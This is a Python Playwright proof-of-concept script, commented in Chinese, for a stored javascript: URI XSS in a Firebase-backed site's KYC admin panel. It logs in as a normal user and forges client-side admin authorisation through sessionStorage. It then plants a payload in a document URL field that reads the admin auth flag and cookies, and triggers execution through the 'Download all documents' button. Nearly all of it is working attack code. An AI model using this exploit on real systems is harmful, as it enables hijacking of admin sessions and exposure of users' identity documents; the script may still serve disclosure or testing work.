#!/usr/bin/env python3
# KYC「Download all documents」javascript: URI → admin 同源 JS 执行（复现脚本）
# 适配：Firebase + Firestore 原生模式、管理端把 KYC 文档字段经 mapper 塞进 <a href> + click() 的站点
#
# 前置：
#   1) 任意自助注册普通账号（role=client）；管理界面仅靠客户端 sessionStorage.adminAuth + ?validate control=true 放行
#   2) verifications.frontImageUrl 由普通用户可写且原样回读（见 firestore-verifications-create-cross-user-status-verified-ky）
#   3) 管理员在 KYC 列表点一次「Download all documents」（真实投递需管理员在线；本脚本用 localStorage 种子复现订阅回调的数据形状）
#
# 用法：
#   export TARGET="https://<target>"
#   export EMAIL="<your-normal-account>" PASSWORD="<REDACTED>" UID="<your-uid>"
#   python kyc_admin_javascript_uri_xss.py
#
# 静态汇点（先 grep 确认）：
#   Admin-<hash>.js:  te=(i,p,_)=>{...const L=document.createElement("a");L.href=i,L.download=E,
#                     document.body.appendChild(L),L.click()...}
#                     button title:"Download all documents", onClick:()=>he(i)
#   verificationService-<hash>.js:  frontIdBase64: s.frontImageUrl
#
import asyncio, json, os, re
from playwright.async_api import async_playwright

TARGET = os.environ.get("TARGET", "https://<target>")
EMAIL  = os.environ.get("EMAIL", "")
PASSWORD = os.environ.get("PASSWORD", "")   # 不要写进报告/知识库
UID    = os.environ.get("UID", "")

# 与 mapper 同形的行；frontIdBase64 即 verificationData.frontImageUrl 的落点
JS_PAYLOAD = ("javascript:void(window.__KYC=JSON.stringify({"
              "admin:sessionStorage.getItem('adminAuth'),"
              "cookie:document.cookie,"
              "origin:location.origin}))")

P = re.match(r'http://([^:]+):([^@]+)@([^:]+):(\d+)', os.environ.get('HTTPS_PROXY', ''))
PROXY = ({"server": f"http://{P.group(3)}:{P.group(4)}",
          "username": P.group(1), "password": P.group(2)} if P else None)


async def login(page):
    await page.goto(f"{TARGET}/login", wait_until="domcontentloaded", timeout=60000)
    await page.wait_for_timeout(3000)
    try:
        await page.get_by_role("button", name=re.compile("Reject All", re.I)).click(timeout=2500)
    except Exception:
        pass
    await page.fill('input[name="email"]', EMAIL)
    await page.fill('input[name="password"]', PASSWORD)
    try:
        await page.get_by_role("button", name=re.compile("LOGIN NOW", re.I)).click(timeout=8000)
    except Exception:
        await page.click('button[type="submit"]', timeout=5000)
    await page.wait_for_timeout(7000)


async def main():
    async with async_playwright() as p:
        browser = await p.chromium.launch(
            executable_path="/usr/bin/google-chrome", headless=True, proxy=PROXY,
            args=["--no-sandbox", "--disable-dev-shm-usage",
                  "--disable-blink-features=AutomationControlled", "--ignore-certificate-errors"])
        ctx = await browser.new_context(viewport={"width": 1600, "height": 1000})
        page = await ctx.new_page()
        await login(page)
        print("logged in", page.url, flush=True)

        # 关键：模拟 Admin 的 verifications 订阅回调写入的缓存 + 客户端放行标记
        seed = await page.evaluate("""([uid,email,js]) => {
          sessionStorage.setItem('adminAuth','authenticated');
          localStorage.setItem('cachedAdminVerifications', JSON.stringify([
            {id:'qa-verif-1', userId:uid, email:email, verificationStatus:'pending',
             verificationData:{frontIdBase64:js, backIdBase64:'', selfieBase64:'',
                               fullName:'QA KYC Probe', idNumber:'QA123',
                               submittedAt:new Date().toISOString()}}
          ]));
          return true;
        }""", [UID, EMAIL, JS_PAYLOAD])
        print("SEED", seed, flush=True)

        await page.goto(f"{TARGET}/admin?validate%20control=true",
                        wait_until="domcontentloaded", timeout=60000)
        await page.wait_for_timeout(12000)

        # 进入 Identity Verification 页
        for sel in ['text=Identity Verification', 'text=Identity Verifications']:
            try:
                await page.locator(sel).first.click(timeout=5000)
                break
            except Exception:
                pass
        await page.wait_for_timeout(2500)

        btn = page.locator('button[title="Download all documents"], '
                           'button[title="Download all documents to your computer"]')
        n = await btn.count()
        print("download buttons:", n, flush=True)
        if n:
            await btn.first.click()
            await page.wait_for_timeout(2500)
            print("KYC_EXEC_RESULT",
                  await page.evaluate("window.__KYC===undefined?null:window.__KYC"), flush=True)

        # 同源阳性对照：证明本环境确实执行 javascript: href
        ctrl = await page.evaluate("""() => {
          const a=document.createElement('a');
          a.href="javascript:void(window.__J=42)"; a.download="x.jpg";
          document.body.appendChild(a); a.click();
          return new Promise(r=>setTimeout(()=>r(window.__J===undefined?null:window.__J),800));
        }""")
        print("JS_HREF_CONTROL", ctrl, flush=True)

        await page.screenshot(path="admin_kyc_probe.png", full_page=False)
        await browser.close()

asyncio.run(main())
